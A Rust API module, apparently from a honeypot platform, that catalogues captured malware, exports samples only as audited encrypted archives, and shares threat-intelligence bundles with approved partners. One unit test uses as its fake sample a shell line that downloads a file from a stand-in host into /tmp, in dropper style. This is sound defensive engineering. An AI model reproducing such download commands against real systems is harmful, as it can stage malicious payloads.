//! Artifacts and malware (docs/05 §2.7): files, scripts, webshells and payloads captured on
//! decoys, with their static analysis, sandbox result and family.
//!
//! Artifacts are malware. Their bytes stay in the [`SampleVault`] port, which is not the
//! shared `ObjectStore` (`downloadObject` serves that one raw). They leave the vault only
//! inside an encrypted archive built by `createArtifactArchive`, audited with requester and
//! reason before a byte is read. `shareArtifact` sends outside the organisation: it needs
//! `feeds.publish`, an established partner from [`ShareSettings`] (docs/07 §6), and
//! `download` as well when the sample goes with the metadata. The default [`CtiSink`] sends
//! nothing.

pub mod malware;
pub mod model;
pub mod zip;

use std::sync::Arc;

use axum::Json;
use axum::response::{IntoResponse, Response};
use bytes::Bytes;
use http::StatusCode;
use rsh_base::BoxFuture;
use rsh_core::ports::ObjectStore;
use rsh_core::ports::memory::{MemoryObjectStore, ObjectStoreLimits};
use rsh_core::{SessionId, Sha256Digest, Timestamp};
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::sync::LazyLock;

use crate::app::{ApiJson, ApiPath, Ctx, ListReq, Registrar, tagged};
use crate::audit::AuditEvent;
use crate::authz::approvals::{ApprovalExecutor, ApprovalKind, ApprovalRequest, Prepared};
use crate::modules::sessions::marks;
use crate::authz::{Access, Decision, Permission};
use crate::contract::{ModuleInfo, ModuleStatus, Op};
use crate::error::{ApiError, ErrorCode};
use crate::etag::{IfMatch, etag};
use crate::ids::ArchiveJobId;
use crate::list::export::ListSource;
use crate::list::{FieldSet, Filter, ListQuery, ListSpec, NoParams, PageOut, SortSpec};
use crate::store::{Repository, Versioned};
pub use model::{
    AnalysisLayer, ArchiveBuilder, ArchiveEncryption, ArchiveEntry, ArchiveError, ArchiveSpec,
    ArrivalKind, Artifact, ArtifactAnalysis, ArtifactCapability, ArtifactCatalog,
    ArtifactCredential, ArtifactFamily, ArtifactFinding, ArtifactIndicator, ArtifactNextStage,
    ArtifactPersistence, ArtifactPortError, ArtifactSighting, ArtifactSignature, BuiltArchive,
    CONVENTIONAL_PASSWORD, Confidence, CtiBundle, CtiError, CtiSink, DetonationState,
    DevArchiveBuilder, DisabledCtiSink, FamilyMethod, FindingSeverity, MemoryArtifactCatalog,
    MemoryCtiSink, MemorySampleVault, SampleVault, SandboxContact, SandboxResult, ShareDestination,
    ShareSettings, StoredArtifact, Tlp, Verdict, artifact_fields,
};

/// Module description.
pub const MODULE: ModuleInfo = ModuleInfo {
    name: "artifacts",
    title: "Artifacts and malware",
    description: "Files, scripts, webshells and payload URLs: static analysis, sandbox, family, \
                  encrypted archives for safe download, push to established CTI partners.",
    status: ModuleStatus::Complete,
};

const KIND: &str = "artifact";
/// Largest total of sample bytes in one archive.
pub const MAX_ARCHIVE_BYTES: u64 = 64 * 1024 * 1024;
/// Archives and shares shown on an artifact page.
pub const MAX_PAGE_HISTORY: usize = 20;
/// Indicators sent in one CTI bundle.
pub const MAX_SHARED_INDICATORS: usize = 5000;

pub use crate::ids::ArtifactShareId;

/// Registers the routes.
pub fn register(r: &mut Registrar) {
    let env = r.env();
    r.port(|| Arc::new(MemoryArtifactCatalog::default()) as Arc<dyn ArtifactCatalog>);
    r.port(|| Arc::new(MemorySampleVault::default()) as Arc<dyn SampleVault>);
    r.port(|| Arc::new(DevArchiveBuilder::new(env, MAX_ARCHIVE_BYTES)) as Arc<dyn ArchiveBuilder>);
    r.repository::<ArchiveJob>("archive_job", 100_000);
    r.repository::<ShareRecord>("share_record", 100_000);
    r.approval_executor(
        ApprovalKind::ArtifactSharing,
        Arc::new(ArtifactSharingExecutor),
    );
    r.port(|| Arc::new(DisabledCtiSink) as Arc<dyn CtiSink>);
    r.port(|| Arc::new(ShareSettings::default()));
    r.port(|| {
        Arc::new(MemoryObjectStore::new(ObjectStoreLimits::default())) as Arc<dyn ObjectStore>
    });

    r.add(
        Op::get(
            "/api/v1/artifacts",
            "listArtifacts",
            Access::Permission(Permission::Read),
        )
        .summary("List artifacts")
        .describe("Hashes, type, family, capabilities and sandbox verdict. Never sample bytes.")
        .list::<Artifact, NoParams>(ListSpec {
            fields: artifact_fields,
            default_sort: "-last_seen",
        }),
        list,
    );
    r.add(
        Op::get(
            "/api/v1/artifacts/{sha256}",
            "getArtifact",
            Access::Permission(Permission::Read),
        )
        .summary("Artifact page: hashes, analysis, sandbox, family, links")
        .describe(
            "With the archives built and the shares made. The entity tag follows the \
                 analysis: send it in `If-Match` to share what you saw.",
        )
        .path_param::<Sha256Digest>("sha256", "SHA-256 of the artifact.")
        .ok::<ArtifactPage>(200, "The artifact.")
        .etag(),
        get,
    );
    r.add(
        Op::post(
            "/api/v1/artifacts/{sha256}/archive",
            "createArtifactArchive",
            Access::Permission(Permission::Download),
        )
        .summary("Build an encrypted archive for safe download")
        .describe(
            "The only way sample bytes leave the platform. Audited with requester and reason \
             before the sample is read. The archive is stored by its digest and downloaded with \
             `downloadObject` (`href`). Password: the conventional `infected` unless given; a \
             given password is never echoed. A sample that holds, or may hold, a credential \
             needs `credentials.cleartext`, to make the archive and to download it, and each \
             time is audited as a reveal.",
        )
        .path_param::<Sha256Digest>("sha256", "SHA-256 of the artifact.")
        .body::<ArchiveRequest>()
        .body_example(json!({"reason": "Detonation in the offline lab for case IR-2026-014", "case_id": "IR-2026-014"}))
        .ok::<ArchiveJob>(202, "The archive, ready to download.")
        .errors(&[
            ErrorCode::PolicyViolation,
            ErrorCode::Conflict,
            ErrorCode::GrantRequired,
        ]),
        archive,
    );
    r.add(
        Op::post(
            "/api/v1/artifacts/{sha256}/share",
            "shareArtifact",
            Access::Permission(Permission::FeedsPublish),
        )
        .summary("Push the artifact bundle to an established CTI partner")
        .describe(
            "Only to a partner listed in the sharing configuration (docs/07 §6), at a marking \
             the partner accepts. With `include_sample`, also needs `download`, a partner that \
             accepts samples, and sends the sample only as an encrypted archive. Audited before \
             anything is sent. Without a configured CTI connector nothing is sent (422).",
        )
        .path_param::<Sha256Digest>("sha256", "SHA-256 of the artifact.")
        .if_match()
        .body::<ShareRequest>()
        .body_example(json!({"destination": "national-cert", "reason": "New loader family seen on the store network", "tlp": "amber"}))
        .ok::<ShareRecord>(202, "Sent.")
        .errors(&[
            ErrorCode::PolicyViolation,
            ErrorCode::Conflict,
            ErrorCode::GrantRequired,
        ])
        .error(crate::error::ErrorCode::NotConfigured),
        share,
    );
    r.add(
        Op::get(
            "/api/v1/share-destinations",
            "listShareDestinations",
            Access::Permission(Permission::Read),
        )
        .summary("Established CTI partners the API may share with")
        .describe(
            "The partners of the sharing configuration (`[[sharing.destinations]]`, docs/07 \
             §6): identifier (the `destination` of `shareArtifact`), name, kind, the most \
             restrictive marking each accepts, whether it accepts samples, and who approved \
             the partnership. Configuration only: no endpoint or credential of the CTI \
             connector. Empty when sharing is not configured.",
        )
        .ok::<ShareDestinations>(200, "The partners."),
        list_destinations,
    );
}

/// The established partners.
#[derive(Clone, Debug, Serialize, JsonSchema)]
pub struct ShareDestinations {
    /// Partners, in configuration order.
    pub destinations: Vec<ShareDestination>,
    /// Whether a CTI connector is configured (without one, `shareArtifact` sends nothing).
    pub connector_configured: bool,
}

async fn list_destinations(ctx: Ctx) -> Result<Json<ShareDestinations>, ApiError> {
    let settings = ctx.port::<ShareSettings>()?;
    let connector_configured = ctx
        .state
        .port::<dyn CtiSink>()
        .is_some_and(|sink| sink.configured());
    Ok(Json(ShareDestinations {
        destinations: settings.destinations.iter().take(1000).cloned().collect(),
        connector_configured,
    }))
}

// --- Records, views and inputs -------------------------------------------------------------

crate::macros::api_enum! {
    /// State of an archive.
    pub enum ArchiveStatus {
        /// Being written.
        Building => "building",
        /// Written; download it from `href`.
        Ready => "ready",
        /// Failed.
        Failed => "failed",
    }
}

crate::macros::api_enum! {
    /// Which password protects an archive.
    pub enum PasswordKind {
        /// The conventional `infected`.
        Conventional => "conventional",
        /// The one given in the request (not stored, not echoed).
        Custom => "custom",
    }
}

/// An encrypted archive of samples, with its chain-of-custody data
/// (`rsh_malware::export::CustodyRecord`).
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize, JsonSchema)]
pub struct ArchiveJob {
    /// Identifier.
    pub id: ArchiveJobId,
    /// Artifact.
    pub sha256: Sha256Digest,
    /// State.
    pub status: ArchiveStatus,
    /// Who asked.
    pub requested_by: String,
    /// When.
    pub requested_at: Timestamp,
    /// Why.
    pub reason: String,
    /// Case reference.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub case_id: Option<String>,
    /// Encryption.
    pub encryption: ArchiveEncryption,
    /// Password used.
    pub password: PasswordKind,
    /// Samples in the archive.
    pub entries: Vec<ArchiveEntry>,
    /// SHA-256 of the archive.
    pub archive_sha256: Sha256Digest,
    /// Archive size in bytes.
    pub archive_size: u64,
    /// Where to download it (`downloadObject`).
    pub href: String,
}

/// A share of an artifact with a partner.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize, JsonSchema)]
pub struct ShareRecord {
    /// Identifier.
    pub id: ArtifactShareId,
    /// Artifact.
    pub sha256: Sha256Digest,
    /// Revision of the artifact that was shared.
    pub artifact_revision: u64,
    /// Partner identifier.
    pub destination: String,
    /// Partner name.
    pub destination_name: String,
    /// Marking.
    pub tlp: Tlp,
    /// The sample went too (as an encrypted archive).
    pub include_sample: bool,
    /// SHA-256 of the archive sent.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub archive_sha256: Option<Sha256Digest>,
    /// Why.
    pub reason: String,
    /// Case reference.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub case_id: Option<String>,
    /// Who shared.
    pub shared_by: String,
    /// When.
    pub shared_at: Timestamp,
    /// Reference returned by the CTI platform.
    pub remote_reference: String,
}

/// The artifact page (schema `ArtifactWithAnalysis`: `ArtifactPage` is the list page).
#[derive(Serialize, JsonSchema)]
#[schemars(rename = "ArtifactWithAnalysis")]
pub struct ArtifactPage {
    /// The artifact.
    #[serde(flatten)]
    pub artifact: Artifact,
    /// Catalog revision (changes with the analysis).
    pub revision: u64,
    /// Entity tag (send it in `If-Match` to share).
    pub etag: String,
    /// Static analysis.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub analysis: Option<ArtifactAnalysis>,
    /// Sandbox result.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub sandbox: Option<SandboxResult>,
    /// Most recent sightings.
    pub recent_sightings: Vec<ArtifactSighting>,
    /// Most recent archives, newest first.
    pub archives: Vec<ArchiveJob>,
    /// Most recent shares, newest first.
    pub shares: Vec<ShareRecord>,
}

/// A request for an encrypted archive.
#[derive(Clone, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ArchiveRequest {
    /// Why the sample leaves the vault (10–1000 characters), recorded in the audit log.
    pub reason: String,
    /// Case reference (1–128 characters).
    #[serde(default)]
    pub case_id: Option<String>,
    /// Encryption (default: the builder's; AES-256 in production).
    #[serde(default)]
    pub encryption: Option<ArchiveEncryption>,
    /// Password (1–128 printable ASCII characters; default `infected`). Never echoed.
    #[serde(default)]
    pub password: Option<String>,
}

impl std::fmt::Debug for ArchiveRequest {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ArchiveRequest")
            .field("reason", &self.reason)
            .field("case_id", &self.case_id)
            .field("encryption", &self.encryption)
            .field("password", &self.password.as_ref().map(|_| "<redacted>"))
            .finish()
    }
}

/// A request to share an artifact.
#[derive(Clone, Debug, Serialize, Deserialize, JsonSchema)]
#[serde(deny_unknown_fields)]
pub struct ShareRequest {
    /// Partner identifier (from the sharing configuration).
    pub destination: String,
    /// Why (10–1000 characters), recorded in the audit log and sent with the bundle.
    pub reason: String,
    /// Marking.
    pub tlp: Tlp,
    /// Send the sample too, as an encrypted archive.
    #[serde(default)]
    pub include_sample: bool,
    /// Case reference (1–128 characters).
    #[serde(default)]
    pub case_id: Option<String>,
}

fn history_fields(time: &'static str) -> FieldSet {
    FieldSet::builder("/id")
        .keyword("id", "/id", "Identifier.")
        .keyword("sha256", "/sha256", "Artifact.")
        .date(time, &format!("/{time}"), "Time.")
        .sortable()
        .time()
        .build()
}

fn archive_fields() -> &'static FieldSet {
    static SET: LazyLock<FieldSet> = LazyLock::new(|| history_fields("requested_at"));
    &SET
}

fn share_fields() -> &'static FieldSet {
    static SET: LazyLock<FieldSet> = LazyLock::new(|| history_fields("shared_at"));
    &SET
}

// --- Validation ----------------------------------------------------------------------------

fn check_text(field: &str, value: &str, min: usize, max: usize) -> Result<(), ApiError> {
    let n = value.trim().chars().count();
    if n < min || value.chars().count() > max || value.chars().any(char::is_control) {
        return Err(ApiError::invalid_field(
            field,
            format!("{min} to {max} characters, no control characters"),
        ));
    }
    Ok(())
}

fn check_case(case_id: &Option<String>) -> Result<Option<String>, ApiError> {
    match case_id {
        None => Ok(None),
        Some(c) => {
            check_text("case_id", c, 1, 128)?;
            Ok(Some(c.trim().to_owned()))
        }
    }
}

fn check_password(p: &str) -> Result<(), ApiError> {
    if p.is_empty() || p.len() > 128 || !p.bytes().all(|b| (0x20..0x7F).contains(&b)) {
        return Err(ApiError::invalid_field(
            "password",
            "1 to 128 printable ASCII characters",
        ));
    }
    Ok(())
}

// --- Helpers -------------------------------------------------------------------------------

async fn load(ctx: &Ctx, sha: &Sha256Digest) -> Result<Versioned<StoredArtifact>, ApiError> {
    ctx.port::<dyn ArtifactCatalog>()?
        .get(sha)
        .await?
        .ok_or_else(|| ApiError::not_found(KIND))
}

fn artifact_etag(sha: &Sha256Digest, revision: u64) -> String {
    etag(KIND, &sha.to_hex(), revision)
}

async fn history<V: Clone + Send + Sync + 'static>(
    repo: &dyn Repository<V>,
    set: &'static FieldSet,
    time: &str,
    sha: &Sha256Digest,
) -> Result<Vec<V>, ApiError> {
    let mut query = ListQuery::all(set, MAX_PAGE_HISTORY).and(Filter::field_equals(
        set,
        "sha256",
        &sha.to_hex(),
    ));
    query.sort = SortSpec::parse(&format!("-{time}"), set)?;
    Ok(repo
        .list(&query)
        .await?
        .items
        .into_iter()
        .map(|(_, v)| v.value)
        .collect())
}

fn vault_error(e: ArtifactPortError) -> ApiError {
    tracing::error!(error = %e, "sample vault failed");
    ApiError::unavailable().detail("the sample vault is unavailable")
}

fn archive_error(e: ArchiveError) -> ApiError {
    match e {
        ArchiveError::UnsupportedEncryption => ApiError::invalid_field(
            "encryption",
            "not written by this platform's archive builder",
        ),
        ArchiveError::SampleMissing(_) => ApiError::new(ErrorCode::Conflict)
            .detail("the platform does not hold the bytes of this artifact"),
        ArchiveError::Invalid(m) => ApiError::new(ErrorCode::PolicyViolation).detail(m),
        ArchiveError::Unavailable(m) => {
            tracing::error!(error = %m, "archive builder failed");
            ApiError::unavailable().detail("the archive builder is unavailable")
        }
    }
}

/// Checks that the vault holds the sample (409 otherwise).
async fn require_sample(ctx: &Ctx, sha: &Sha256Digest) -> Result<(), ApiError> {
    if ctx
        .port::<dyn SampleVault>()?
        .contains(sha)
        .await
        .map_err(vault_error)?
    {
        Ok(())
    } else {
        Err(ApiError::new(ErrorCode::Conflict)
            .detail("the platform does not hold the bytes of this artifact"))
    }
}

async fn build_archive(ctx: &Ctx, spec: &ArchiveSpec) -> Result<BuiltArchive, ApiError> {
    let vault = ctx.port::<dyn SampleVault>()?;
    let built = ctx
        .port::<dyn ArchiveBuilder>()?
        .build(vault.as_ref(), spec)
        .await
        .map_err(archive_error)?;
    // Defence in depth: an archive must not contain the sample in the clear.
    for sha in &spec.samples {
        if let Some(raw) = vault.get(sha).await.map_err(vault_error)?
            && raw.len() >= 16
            && built.bytes.windows(raw.len()).any(|w| w == raw.as_ref())
        {
            tracing::error!(sample = %sha, "archive builder wrote a sample in the clear; refused");
            return Err(ApiError::internal());
        }
    }
    Ok(built)
}

// --- Handlers ------------------------------------------------------------------------------

async fn list(ctx: Ctx, ListReq(req): ListReq) -> Result<Response, ApiError> {
    let catalog = ctx.port::<dyn ArtifactCatalog>()?;
    let source: Arc<dyn ListSource<Artifact>> = Arc::new(
        move |q: ListQuery| -> BoxFuture<'static, Result<PageOut<Artifact>, ApiError>> {
            let catalog = catalog.clone();
            Box::pin(async move { Ok(catalog.search(&q).await?) })
        },
    );
    ctx.list(req, source).await
}

async fn get(ctx: Ctx, ApiPath(sha): ApiPath<Sha256Digest>) -> Result<Response, ApiError> {
    let v = load(&ctx, &sha).await?;
    let archives = history(
        ctx.port::<dyn Repository<ArchiveJob>>()?.as_ref(),
        archive_fields(),
        "requested_at",
        &sha,
    )
    .await?;
    let shares = history(
        ctx.port::<dyn Repository<ShareRecord>>()?.as_ref(),
        share_fields(),
        "shared_at",
        &sha,
    )
    .await?;
    let tag = artifact_etag(&sha, v.revision);
    let StoredArtifact {
        artifact,
        analysis,
        sandbox,
        recent_sightings,
    } = v.value;
    let page = ArtifactPage {
        // Exact match only: the list filter is case-insensitive, digests are not.
        archives: archives.into_iter().filter(|a| a.sha256 == sha).collect(),
        shares: shares.into_iter().filter(|s| s.sha256 == sha).collect(),
        artifact,
        revision: v.revision,
        etag: tag.clone(),
        analysis,
        sandbox,
        recent_sightings,
    };
    Ok(tagged(StatusCode::OK, &tag, &page))
}

async fn archive(
    ctx: Ctx,
    ApiPath(sha): ApiPath<Sha256Digest>,
    ApiJson(body): ApiJson<ArchiveRequest>,
) -> Result<Response, ApiError> {
    check_text("reason", &body.reason, 10, 1000)?;
    let case_id = check_case(&body.case_id)?;
    if let Some(p) = &body.password {
        check_password(p)?;
    }
    let artifact = load(&ctx, &sha).await?.value;
    let builder = ctx.port::<dyn ArchiveBuilder>()?;
    let encryption = body
        .encryption
        .unwrap_or_else(|| builder.default_encryption());
    if !builder.supports(encryption) {
        return Err(ApiError::invalid_field(
            "encryption",
            "not written by this platform's archive builder",
        ));
    }
    require_sample(&ctx, &sha).await?;
    // A sample that holds a credential leaves only for who may read clear passwords.
    let marked = match sample_mark(&ctx, &sha, &artifact).await? {
        Some((why, decision)) => {
            marks::reveal(
                &ctx,
                &decision,
                KIND,
                sha.to_hex(),
                json!({ "why": why, "archive": true }),
            )
            .await?;
            true
        }
        None => false,
    };
    let id = ArchiveJobId::generate(ctx.env());
    let now = ctx.now();
    let me = ctx.principal().id.clone();
    let reason = body.reason.trim().to_owned();
    let password_kind = if body.password.is_some() {
        PasswordKind::Custom
    } else {
        PasswordKind::Conventional
    };
    // Audit first: no sample byte is read for an export that cannot be recorded.
    ctx.audit(AuditEvent::object(KIND, sha.to_hex()).detail(json!({
        "archive_id": id,
        "requested_by": me,
        "reason": reason,
        "case_id": case_id,
        "encryption": encryption.as_str(),
        "password": password_kind.as_str(),
        "samples": [sha.to_hex()],
    })))
    .await?;
    let spec = ArchiveSpec {
        archive_id: id,
        requested_by: me.clone(),
        reason: reason.clone(),
        case_id: case_id.clone(),
        samples: vec![sha],
        encryption,
        password: body
            .password
            .clone()
            .unwrap_or_else(|| CONVENTIONAL_PASSWORD.to_owned()),
        requested_at: now,
    };
    let built = build_archive(&ctx, &spec).await?;
    let stored = ctx
        .port::<dyn ObjectStore>()?
        .put(built.bytes.clone())
        .await
        .map_err(|e| {
            tracing::error!(error = %e, "object store refused an archive");
            ApiError::unavailable().detail("the object store is unavailable")
        })?;
    // The platform built it; downloading it asks for the same as making it.
    marks::mark_built(&ctx, &stored.sha256, marked).await?;
    let job = ArchiveJob {
        id,
        sha256: sha,
        status: ArchiveStatus::Ready,
        requested_by: me,
        requested_at: now,
        reason,
        case_id,
        encryption: built.encryption,
        password: password_kind,
        entries: built.entries,
        archive_sha256: stored.sha256,
        archive_size: stored.size,
        href: format!("/api/v1/objects/{}", stored.sha256.to_hex()),
    };
    ctx.port::<dyn Repository<ArchiveJob>>()?
        .insert(&id.to_string(), job.clone())
        .await?;
    Ok((StatusCode::ACCEPTED, Json(job)).into_response())
}

async fn share(
    ctx: Ctx,
    if_match: IfMatch,
    ApiPath(sha): ApiPath<Sha256Digest>,
    ApiJson(body): ApiJson<ShareRequest>,
) -> Result<Response, ApiError> {
    check_text("destination", &body.destination, 1, 64)?;
    check_text("reason", &body.reason, 10, 1000)?;
    let v = load(&ctx, &sha).await?;
    if_match.check(&artifact_etag(&sha, v.revision))?;
    let record = perform_share(&ctx, sha, v, body, None).await?;
    Ok((StatusCode::ACCEPTED, Json(record)).into_response())
}

/// The mark of a sample and the right that lets this caller have its bytes all the same
/// (refused, and recorded as refused, without it).
async fn sample_mark(
    ctx: &Ctx,
    sha: &Sha256Digest,
    artifact: &StoredArtifact,
) -> Result<Option<(marks::Withheld, Decision)>, ApiError> {
    let seen_in: Vec<SessionId> = artifact
        .recent_sightings
        .iter()
        .filter_map(|s| s.session_id)
        .collect();
    let holder = marks::cleartext(ctx).await.is_some();
    let seen = (artifact.artifact.first_seen, artifact.artifact.last_seen);
    let Some(why) = marks::of_sample(ctx, sha, &seen_in, seen, holder).await? else {
        return Ok(None);
    };
    let decision = ctx
        .require(Permission::CleartextPasswords)
        .await
        .map_err(|e| e.detail(why.detail()))?;
    Ok(Some((why, decision)))
}

/// The partner of `body` and the checks that do not depend on time: partner listed, marking
/// accepted, sample accepted and stored. Returns the partner and the case reference.
async fn share_checks(
    ctx: &Ctx,
    sha: &Sha256Digest,
    artifact: &StoredArtifact,
    body: &ShareRequest,
) -> Result<
    (
        ShareDestination,
        Option<String>,
        Option<(marks::Withheld, Decision)>,
    ),
    ApiError,
> {
    check_text("destination", &body.destination, 1, 64)?;
    check_text("reason", &body.reason, 10, 1000)?;
    let case_id = check_case(&body.case_id)?;
    // Before anyone is asked to approve a share nothing could send.
    ctx.port::<dyn CtiSink>()?;
    let settings = ctx.port::<ShareSettings>()?;
    let dest = settings
        .destinations
        .iter()
        .find(|d| d.id == body.destination.trim())
        .cloned()
        .ok_or_else(|| {
            ApiError::new(ErrorCode::PolicyViolation).detail(
                "not an established sharing partner; partners come from the sharing configuration",
            )
        })?;
    if body.tlp > dest.max_tlp {
        return Err(ApiError::new(ErrorCode::PolicyViolation).detail(format!(
            "{} accepts at most TLP {}",
            dest.name,
            dest.max_tlp.as_str()
        )));
    }
    if body.include_sample {
        // Samples leaving the platform need the download permission as well.
        ctx.require(Permission::Download).await?;
        if !dest.allows_samples {
            return Err(ApiError::new(ErrorCode::PolicyViolation)
                .detail(format!("{} does not accept samples", dest.name)));
        }
        require_sample(ctx, sha).await?;
    }
    let marked = if body.include_sample {
        sample_mark(ctx, sha, artifact).await?
    } else {
        None
    };
    Ok((dest, case_id, marked))
}

/// Sends the bundle of `v` to the partner of `body` and records the share (`approval`: the
/// platform approval it executes, when it went through one).
async fn perform_share(
    ctx: &Ctx,
    sha: Sha256Digest,
    v: Versioned<StoredArtifact>,
    body: ShareRequest,
    approval: Option<crate::ids::ApprovalId>,
) -> Result<ShareRecord, ApiError> {
    let (dest, case_id, marked) = share_checks(ctx, &sha, &v.value, &body).await?;
    if let Some((why, decision)) = &marked {
        marks::reveal(
            ctx,
            decision,
            KIND,
            sha.to_hex(),
            json!({ "why": why, "shared_with": dest.id }),
        )
        .await?;
    }
    let id = ArtifactShareId::generate(ctx.env());
    let now = ctx.now();
    let me = ctx.principal().id.clone();
    let reason = body.reason.trim().to_owned();
    let mut event = AuditEvent::object(KIND, sha.to_hex());
    if let Some(a) = approval {
        event = event.approval(a);
    }
    ctx.audit(event.detail(json!({
        "share_id": id,
        "destination": dest.id,
        "destination_name": dest.name,
        "partner_approved_by": dest.approved_by,
        "partner_reference": dest.reference,
        "tlp": body.tlp.as_str(),
        "include_sample": body.include_sample,
        "reason": reason,
        "case_id": case_id,
        "artifact_revision": v.revision,
    })))
    .await?;
    let mut archive: Option<BuiltArchive> = None;
    if body.include_sample {
        let builder = ctx.port::<dyn ArchiveBuilder>()?;
        let spec = ArchiveSpec {
            archive_id: ArchiveJobId::generate(ctx.env()),
            requested_by: me.clone(),
            reason: format!("share {id} with {}: {reason}", dest.id),
            case_id: case_id.clone(),
            samples: vec![sha],
            encryption: builder.default_encryption(),
            password: CONVENTIONAL_PASSWORD.to_owned(),
            requested_at: now,
        };
        archive = Some(build_archive(ctx, &spec).await?);
    }
    let archive_sha256 = archive.as_ref().map(|a| Sha256Digest::of(&a.bytes));
    let mut indicators = v
        .value
        .analysis
        .as_ref()
        .map(|a| a.indicators.clone())
        .unwrap_or_default();
    indicators.truncate(MAX_SHARED_INDICATORS);
    let bundle = CtiBundle {
        share_id: id.to_string(),
        destination: dest.clone(),
        tlp: body.tlp,
        artifact: v.value.artifact.clone(),
        indicators,
        shared_by: me.clone(),
        shared_at: now,
        archive_sha256,
        archive_encryption: archive.as_ref().map(|a| a.encryption),
        archive: archive.map(|a| -> Bytes { a.bytes }),
    };
    let remote_reference = ctx
        .port::<dyn CtiSink>()?
        .send(&bundle)
        .await
        .map_err(|e| match e {
            CtiError::Disabled => ApiError::not_configured(crate::inventory::CTI_SHARING),
            CtiError::Refused(m) => {
                tracing::warn!(error = %m, destination = %dest.id, "CTI platform refused a bundle");
                ApiError::new(ErrorCode::PolicyViolation)
                    .detail("the CTI platform refused the bundle")
            }
            CtiError::Unavailable(m) => {
                tracing::error!(error = %m, destination = %dest.id, "CTI platform unavailable");
                ApiError::unavailable().detail("the CTI platform is unavailable; nothing was sent")
            }
        })?;
    let record = ShareRecord {
        id,
        sha256: sha,
        artifact_revision: v.revision,
        destination: dest.id,
        destination_name: dest.name,
        tlp: body.tlp,
        include_sample: body.include_sample,
        archive_sha256,
        reason,
        case_id,
        shared_by: me,
        shared_at: now,
        remote_reference: remote_reference.chars().take(256).collect(),
    };
    ctx.port::<dyn Repository<ShareRecord>>()?
        .insert(&id.to_string(), record.clone())
        .await?;
    Ok(record)
}

/// Executes approved `artifact.sharing` approvals (requested through `createApproval` with
/// the artifact's SHA-256 as object and a [`ShareRequest`] as change): the bundle is sent once,
/// while the artifact is at the revision the request was made against.
pub struct ArtifactSharingExecutor;

impl ApprovalExecutor for ArtifactSharingExecutor {
    fn prepare<'a>(
        &'a self,
        ctx: &'a Ctx,
        object_id: &'a str,
        change: &'a serde_json::Value,
    ) -> BoxFuture<'a, Result<Prepared, ApiError>> {
        Box::pin(async move {
            let sha = Sha256Digest::parse(object_id)
                .map_err(|_| ApiError::invalid_field("object_id", "an artifact SHA-256"))?;
            let body: ShareRequest = serde_json::from_value(change.clone()).map_err(|e| {
                ApiError::invalid_field("change", crate::error::clip(&e.to_string(), 200))
            })?;
            let v = load(ctx, &sha).await?;
            let (dest, _, _) = share_checks(ctx, &sha, &v.value, &body).await?;
            let mut normalised = body.clone();
            normalised.destination = dest.id.clone();
            normalised.reason = body.reason.trim().to_owned();
            Ok(Prepared {
                object_revision: v.revision,
                change: serde_json::to_value(&normalised).map_err(|_| ApiError::internal())?,
                summary: format!(
                    "share artifact {} with {} at TLP {}{}",
                    sha.to_hex(),
                    crate::error::clip(&dest.name, 100),
                    body.tlp.as_str(),
                    if body.include_sample {
                        ", sample included (encrypted)"
                    } else {
                        ""
                    }
                ),
            })
        })
    }

    fn execute<'a>(
        &'a self,
        ctx: &'a Ctx,
        request: &'a ApprovalRequest,
    ) -> BoxFuture<'a, Result<serde_json::Value, ApiError>> {
        Box::pin(async move {
            let sha = Sha256Digest::parse(&request.object_id)
                .map_err(|_| ApiError::new(ErrorCode::ApprovalStale))?;
            let body: ShareRequest = serde_json::from_value(request.change.clone())
                .map_err(|_| ApiError::new(ErrorCode::ApprovalStale))?;
            let v = load(ctx, &sha).await?;
            if v.revision != request.object_revision {
                return Err(ApiError::new(ErrorCode::ApprovalStale)
                    .detail("the artifact changed after the request; request the share again"));
            }
            let record = perform_share(ctx, sha, v, body, Some(request.id)).await?;
            Ok(serde_json::to_value(&record).unwrap_or_default())
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tlp_orders_from_clear_to_red() {
        assert!(Tlp::Clear < Tlp::Green && Tlp::Green < Tlp::Amber);
        assert!(Tlp::Amber < Tlp::AmberStrict && Tlp::AmberStrict < Tlp::Red);
    }

    #[test]
    fn password_rules() {
        assert!(check_password("infected").is_ok());
        assert!(check_password("").is_err());
        assert!(check_password("é").is_err());
        assert!(check_password(&"a".repeat(129)).is_err());
    }

    #[test]
    fn archive_request_debug_redacts_password() {
        let r = ArchiveRequest {
            reason: "for the offline lab".into(),
            case_id: None,
            encryption: None,
            password: Some("s3cr3t-pass".into()),
        };
        assert!(!format!("{r:?}").contains("s3cr3t"));
    }

    #[tokio::test]
    async fn dev_builder_encrypts_and_refuses_aes() {
        let env: Arc<dyn rsh_base::Env> = Arc::new(rsh_base::TestEnv::default());
        let vault = MemorySampleVault::new(1 << 20);
        let sample = Bytes::from_static(b"#!/bin/sh\nwget http://example.test/x -O /tmp/x\n");
        let sha = vault.put(sample.clone()).unwrap();
        let b = DevArchiveBuilder::new(env.clone(), 1 << 20);
        let mut spec = ArchiveSpec {
            archive_id: ArchiveJobId::generate(env.as_ref()),
            requested_by: "user:ana".into(),
            reason: "test".into(),
            case_id: None,
            samples: vec![sha],
            encryption: ArchiveEncryption::ZipCrypto,
            password: "infected".into(),
            requested_at: Timestamp::now(env.as_ref()),
        };
        let built = b.build(&vault, &spec).await.unwrap();
        assert!(
            !built
                .bytes
                .windows(sample.len())
                .any(|w| w == sample.as_ref())
        );
        let entries = zip::read_encrypted(&built.bytes, "infected").unwrap();
        assert_eq!(entries[0].1, sample.to_vec());
        assert_eq!(entries[1].0, "custody.json");
        spec.encryption = ArchiveEncryption::Aes256;
        assert_eq!(
            b.build(&vault, &spec).await.err(),
            Some(ArchiveError::UnsupportedEncryption)
        );
        spec.encryption = ArchiveEncryption::ZipCrypto;
        spec.samples = vec![Sha256Digest::of(b"absent")];
        assert!(matches!(
            b.build(&vault, &spec).await,
            Err(ArchiveError::SampleMissing(_))
        ));
    }
}
